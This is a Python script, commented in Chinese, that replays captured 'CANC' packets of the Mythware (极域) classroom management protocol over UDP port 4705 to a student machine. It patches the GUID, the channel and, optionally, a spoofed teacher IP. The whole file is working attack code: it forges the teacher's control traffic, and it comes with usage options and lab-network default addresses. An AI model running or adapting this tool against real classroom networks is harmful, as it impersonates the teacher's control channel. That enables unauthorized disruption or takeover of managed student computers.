#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""极域 4705 CANC 重放器：用真实抓包字节打底，只改必要字段。

用途：验证「学生是否因为我们自造的 CANC 尾部字段不对而忽略我们」。
      我们自己拼的 CANC 在 0x32..0x6F 是一段静态照抄（来自另一次抓包），
      而真实教师的 CANC 在这段是**每包轮换**的内容（实测 44 条里有 2–3 种取值）。
      本工具直接把一条真实 CANC 原样重放，只替换：
        0x0C..0x1B  事务 GUID（随机）
        0x1C       通道号（1 字节位域）
        0x20       教师 IPv4（可选，默认保持抓包原值）

用法：
    python canc_replay.py --hex-file real_canc.hex --target 192.168.100.165 \
        --count 28 --interval 0.5 [--ip 192.168.100.157] [--channel 1] [--dry-run]
"""

import argparse
import os
import random
import socket
import struct
import sys
import time

CANC_LEN = 112


def load_hex(path):
    with open(path, "r", encoding="utf-8") as f:
        raw = f.read().strip()
    return bytearray(bytes.fromhex(raw))


def patch(pkt, guid=None, ip=None, channel=None):
    if len(pkt) != CANC_LEN or pkt[:4] != b"CANC":
        raise ValueError("not a 112-byte CANC")
    out = bytearray(pkt)
    if guid is None:
        guid = bytes(random.getrandbits(8) for _ in range(16))
    out[0x0C:0x1C] = guid
    if channel is not None:
        # 0x1C 是 u32 位域：bit0-7 通道号 / bit8-15 成员数 / bit16 locked / bit17+ 名称字符数
        head = struct.unpack_from("<I", out, 0x1C)[0]
        head = (head & ~0xFF) | (channel & 0xFF)
        struct.pack_into("<I", out, 0x1C, head)
    if ip is not None:
        out[0x20:0x24] = socket.inet_aton(ip)
    return bytes(out), guid.hex()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--hex-file", required=True, help="真实 CANC 的 112 字节 hex")
    ap.add_argument("--target", default="192.168.100.165")
    ap.add_argument("--port", type=int, default=4705)
    ap.add_argument("--count", type=int, default=28)
    ap.add_argument("--interval", type=float, default=0.5)
    ap.add_argument("--ip", default=None, help="覆盖 0x20 的教师 IP；不给就保持抓包原值")
    ap.add_argument("--channel", type=int, default=None)
    ap.add_argument("--source", default="192.168.100.157", help="本机源 IP，绑到实验网段")
    ap.add_argument("--dry-run", action="store_true")
    args = ap.parse_args()

    base = load_hex(args.hex_file)
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    if not args.dry_run:
        s.bind((args.source, 0))
    print("BASE len=%d tail=%s" % (len(base), base[0x30:].hex()))
    for i in range(args.count):
        pkt, guid = patch(base, ip=args.ip, channel=args.channel)
        if args.dry_run:
            if i == 0:
                print("DRYRUN hex=%s" % pkt.hex())
                print("DRYRUN guid=%s ip=%s channel=%s" % (guid, args.ip, args.channel))
        else:
            s.sendto(pkt, (args.target, args.port))
        if i + 1 < args.count:
            time.sleep(args.interval)
    if not args.dry_run:
        print("SENT=%d target=%s:%d" % (args.count, args.target, args.port))
    s.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
